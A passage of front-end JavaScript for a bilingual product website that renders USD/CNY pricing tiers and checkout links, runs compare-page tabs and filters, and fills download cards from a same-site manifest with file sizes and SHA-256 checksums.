        btn.classList.toggle("is-active", active);
        btn.setAttribute("aria-pressed", active ? "true" : "false");
      }

      for (const btn of root.querySelectorAll("[data-pricing-currency]")) {
        const active = btn.dataset.pricingCurrency === currency;
        btn.classList.toggle("is-active", active);
        btn.setAttribute("aria-pressed", active ? "true" : "false");
      }

      const proSlot = root.querySelector('[data-price-slot="pro"]');
      if (proSlot) {
        const d = pack.pro[cycle];
        const amt = proSlot.querySelector(".pricing-amount");
        const per = proSlot.querySelector(".pricing-period");
        const str = proSlot.querySelector(".pricing-strike");
        const sub = proSlot.querySelector(".pricing-subnote");
        if (amt) amt.textContent = d.amount;
        if (per) per.textContent = d.period;
        if (str) {
          str.textContent = d.strike;
          str.classList.toggle("hidden", !d.strike);
        }
        if (sub) sub.textContent = d.sub;
      }

      const founderSlot = root.querySelector('[data-price-slot="pro-founder"]');
      if (founderSlot) {
        const d = pack.founder;
        const amt = founderSlot.querySelector(".founder-strip-num");
        const per = founderSlot.querySelector(".pricing-period");
        const str = founderSlot.querySelector(".pricing-strike");
        const meta = founderSlot.querySelector(".founder-strip-meta");
        if (amt) amt.textContent = d.amount;
        if (per) per.textContent = d.period;
        if (str) str.textContent = d.strike;
        if (meta) meta.textContent = cycle === "monthly" ? d.metaMonthly : d.metaAnnual;
      }

      const teamSlot = root.querySelector('[data-price-slot="team"]');
      if (teamSlot) {
        const d = pack.team[cycle];
        const amt = teamSlot.querySelector(".pricing-amount");
        const per = teamSlot.querySelector(".pricing-period");
        const str = teamSlot.querySelector(".pricing-strike");
        const sub = teamSlot.querySelector(".pricing-subnote");
        if (amt) amt.textContent = d.amount;
        if (per) per.textContent = d.period;
        if (str) {
          str.textContent = d.strike;
          str.classList.toggle("hidden", !d.strike);
        }
        if (sub) sub.textContent = d.sub;
      }

      const entSlot = root.querySelector('[data-price-slot="enterprise"]');
      if (entSlot) {
        const d = pack.enterprise;
        const amt = entSlot.querySelector(".pricing-amount");
        const per = entSlot.querySelector(".pricing-period");
        const sub = entSlot.querySelector(".pricing-subnote");
        if (amt) amt.textContent = d.amount;
        if (per) per.textContent = d.period;
        if (sub) sub.textContent = d.sub;
      }

      const heroFounder = document.getElementById("heroFounderPrice");
      if (heroFounder) {
        heroFounder.textContent = currency === "CNY"
          ? (isZh ? "¥58 / 年（标准 ¥88/年）" : "¥58 / yr (Std ¥88)")
          : (isZh ? "$15 / 年（标准 $24/年）" : "$15 / yr (Std $24)");
      }

      const useCnyStore = currency === "CNY" && Boolean(CNY_VOUCHER_STORE_URLS.founder_annual);
      const founderHref = useCnyStore
        ? CNY_VOUCHER_STORE_URLS.founder_annual
        : billingPortalUrl("founder_annual");
      const proPlanCode = cycle === "monthly" ? "pro_monthly" : "pro_annual";
      const proHref =
        currency === "CNY" && cycle === "annual" && CNY_VOUCHER_STORE_URLS.pro_annual
          ? CNY_VOUCHER_STORE_URLS.pro_annual
          : billingPortalUrl(proPlanCode);

      for (const link of root.querySelectorAll("[data-checkout-cta]")) {
        const slot = link.dataset.checkoutCta;
        if (slot === "hero-founder" || slot === "pro-founder" || slot === "card-founder" || slot === "panel-primary") {
          link.setAttribute("href", founderHref);
          if (useCnyStore) {
            link.setAttribute("target", "_blank");
            link.setAttribute("rel", "noopener");
          } else {
            link.removeAttribute("target");
            link.removeAttribute("rel");
          }
          if (slot === "hero-founder") {
            link.textContent = isZh
              ? (currency === "CNY"
                  ? (useCnyStore ? "立即购买创始卡密（¥58/年）" : "立即开通创始席位（¥58 / $15 年付）")
                  : "前往 Creem 在线结账（$15/年）")
              : (currency === "CNY" ? "Claim Founder Seat (¥58 / $15 yr)" : "Claim Founder Seat ($15/yr)");
          } else if (slot === "pro-founder") {
            link.textContent = isZh
              ? (currency === "CNY"
                  ? (useCnyStore ? "购买创始年卡（¥58/年）" : "立即开通创始席位")
                  : "Creem 开通（$15/年）")
              : (currency === "CNY" ? "Claim Founder (¥58/yr)" : "Claim Founder ($15/yr)");
          } else if (slot === "panel-primary") {
            link.textContent = isZh
              ? (useCnyStore ? "去购买国内卡密 / 在线结账" : "去在线结账 / 核销卡密")
              : "Instant Checkout ($15/yr)";
          }
        } else if (slot === "pro-standard") {
          link.setAttribute("href", proHref);
          link.textContent = isZh
            ? (cycle === "monthly" ? "标准 Pro 月付" : "标准 Pro 年付")
            : (cycle === "monthly" ? "Standard Pro ($2.9/mo)" : "Standard Pro ($24/yr)");
        } else if (slot === "team") {
          link.setAttribute("href", billingPortalUrl("team_annual"));
        }
      }

      for (const pill of root.querySelectorAll("[data-reserve-plan]")) {
        const active = pill.dataset.reservePlan === reservePlan;
        pill.classList.toggle("is-active", active);
        pill.setAttribute("aria-pressed", active ? "true" : "false");
      }

      const tpl = buildReservationTemplate();
      const tplEl = root.querySelector("[data-reserve-template]");
      const copyBtn = root.querySelector("[data-reserve-copy]");
      if (tplEl) tplEl.textContent = tpl;
      if (copyBtn) copyBtn.dataset.copy = tpl;
    }

    for (const btn of root.querySelectorAll("[data-pricing-cycle]")) {
      btn.addEventListener("click", () => {
        cycle = btn.dataset.pricingCycle === "monthly" ? "monthly" : "annual";
        renderPricing();
      });
    }

    for (const btn of root.querySelectorAll("[data-pricing-currency]")) {
      btn.addEventListener("click", () => {
        currency = btn.dataset.pricingCurrency === "CNY" ? "CNY" : "USD";
        renderPricing();
      });
    }

    for (const pill of root.querySelectorAll("[data-reserve-plan]")) {
      pill.addEventListener("click", () => {
        reservePlan = pill.dataset.reservePlan || "founder";
        renderPricing();
      });
    }

    for (const cta of root.querySelectorAll("[data-select-plan]")) {
      cta.addEventListener("click", () => {
        reservePlan = cta.dataset.selectPlan || "founder";
        renderPricing();
      });
    }

    renderPricing();
  }

  // ==================== COMPARE PAGE INTERACTIONS ====================
  function initComparePage() {
    const root = document.querySelector("[data-compare-root]");
    if (!root) return;

    const isZh = (root.dataset.compareLang || document.documentElement.lang || "")
      .toLowerCase()
      .startsWith("zh");

    const scenarioBtns = [...root.querySelectorAll("[data-scenario-btn]")];
    const scenarioPanels = [...root.querySelectorAll("[data-scenario-panel]")];
    const tablist = root.querySelector(".compare-scenario-tabs");

    function activateScenario(key, focusBtn = false) {
      for (const btn of scenarioBtns) {
        const active = btn.dataset.scenarioBtn === key;
        btn.classList.toggle("is-active", active);
        btn.setAttribute("aria-selected", active ? "true" : "false");
        btn.tabIndex = active ? 0 : -1;
        if (active && focusBtn) btn.focus();
      }
      for (const panel of scenarioPanels) {
        const active = panel.dataset.scenarioPanel === key;
        panel.classList.toggle("hidden", !active);
      }
    }

    if (scenarioBtns.length && scenarioPanels.length) {
      for (const btn of scenarioBtns) {
        btn.addEventListener("click", () => {
          activateScenario(btn.dataset.scenarioBtn || "");
        });
      }

      if (tablist) {
        tablist.addEventListener("keydown", (e) => {
          if (e.key !== "ArrowRight" && e.key !== "ArrowLeft") return;
          const idx = scenarioBtns.findIndex((b) => b.classList.contains("is-active"));
          if (idx < 0) return;
          e.preventDefault();
          const step = e.key === "ArrowRight" ? 1 : -1;
          const next = scenarioBtns[(idx + step + scenarioBtns.length) % scenarioBtns.length];
          if (next) activateScenario(next.dataset.scenarioBtn || "", true);
        });
      }

      const initialBtn = scenarioBtns.find((b) => b.classList.contains("is-active")) || scenarioBtns[0];
      if (initialBtn) activateScenario(initialBtn.dataset.scenarioBtn || "");
    }

    const filterBtns = [...root.querySelectorAll("[data-matrix-filter]")];
    const dataRows = [...root.querySelectorAll("tbody tr[data-cat]")];
    const groupRows = [...root.querySelectorAll("tbody tr.compare-group-row[data-group-cat]")];
    const countEl = root.querySelector("[data-matrix-count]");

    function applyMatrixFilter(cat) {
      let visible = 0;
      for (const row of dataRows) {
        const show = cat === "all" || row.dataset.cat === cat;
        row.classList.toggle("is-filtered-out", !show);
        if (show) visible += 1;
      }
      for (const grow of groupRows) {
        const show = cat === "all" || grow.dataset.groupCat === cat;
        grow.classList.toggle("is-filtered-out", !show);
      }
      for (const btn of filterBtns) {
        const active = btn.dataset.matrixFilter === cat;
        btn.classList.toggle("is-active", active);
        btn.setAttribute("aria-pressed", active ? "true" : "false");
      }
      if (countEl) {
        countEl.textContent = isZh
          ? `当前显示 ${visible} / ${dataRows.length} 项工程维度`
          : `Showing ${visible} of ${dataRows.length} dimensions`;
      }
    }

    if (filterBtns.length && dataRows.length) {
      for (const btn of filterBtns) {
        btn.addEventListener("click", () => {
          applyMatrixFilter(btn.dataset.matrixFilter || "all");
        });
      }
      applyMatrixFilter("all");
    }
  }

  async function initDownloadsManifest() {
    if (document.body?.dataset?.page !== "dl") return;
    if (window.location.protocol === "file:") return;
    try {
      const resp = await fetch("downloads/latest.json", { cache: "no-store" });
      if (!resp.ok) return;
      const manifest = await resp.json();
      if (!manifest || !manifest.platforms) return;
      cachedManifest = manifest;
      updateRecommendedDownload(detectedOsKey, cachedManifest);

      const badge = document.getElementById("dlVersionBadge");
      if (badge && manifest.version) {
        badge.textContent = `v${manifest.version} · SHA-256`;
      }

      for (const [key, info] of Object.entries(manifest.platforms)) {
        const card = document.querySelector(`[data-platform="${key}"]`);
        if (!card || !info) continue;
        const sizeEl = card.querySelector("[data-dl-size]");
        const shaEl = card.querySelector("[data-dl-sha]");
        const copyBtn = card.querySelector(".copy-mini");
        const linkEl = card.querySelector("[data-dl-link]");
        if (sizeEl && info.size_human) {
          sizeEl.textContent = `Size: ${info.size_human}`;
        }
        if (shaEl && info.sha256) {
          shaEl.textContent = `SHA256: ${info.sha256}`;
          shaEl.title = info.sha256;
        }
        if (copyBtn && info.sha256) {
          copyBtn.dataset.copy = info.sha256;
        }
        if (linkEl && info.filename) {
          linkEl.href = `downloads/${encodeURIComponent(info.filename)}?v=${encodeURIComponent(manifest.version || "1")}`;
          linkEl.download = info.filename;
          linkEl.textContent = `Download ${info.filename}`;
        }
      }

      const tbody = document.getElementById("checksumTableBody");
      if (tbody) {
        const rows = Object.values(manifest.platforms).filter(
          (p) => p && p.filename && p.sha256
        );
        if (rows.length > 0) {
          tbody.textContent = "";
          for (const p of rows) {
            const tr = document.createElement("tr");
            const tdFile = document.createElement("td");
            tdFile.className = "nowrap-cell";
            const codeFile = document.createElement("code");
            codeFile.textContent = p.filename;
            tdFile.appendChild(codeFile);

            const tdTarget = document.createElement("td");
            tdTarget.className = "nowrap-cell";
            tdTarget.textContent = p.target || p.label || "-";

            const tdSize = document.createElement("td");
            tdSize.className = "nowrap-cell";
            tdSize.textContent = p.size_human || "-";

            const tdSha = document.createElement("td");
            tdSha.className = "nowrap-cell";
            const codeSha = document.createElement("code");
            codeSha.textContent = p.sha256;
            tdSha.appendChild(codeSha);

            tr.append(tdFile, tdTarget, tdSize, tdSha);
            tbody.appendChild(tr);
          }
        }
      }
    } catch {
      // Preserve static fallback markup when manifest fetch fails
    }
  }

  initLangToggle();
  initMobileMenu();
  initCopyButtons();
  initHeroModes();
  initPolicySimulator();
  initTabs();
  initOsDetect();
  initDocsScrollSpy();
  initPricingPage();
  initComparePage();
  initScrollReveals();
  initDownloadsManifest();

  const reprobeBtn = document.getElementById("reprobeBtn");
  if (reprobeBtn) {
    reprobeBtn.addEventListener("click", async () => {
      await probeRelay();
      showToast(I18N ? I18N.t("toast.reprobed") : "Refreshed");
    });
  }
  probeRelay();
})();
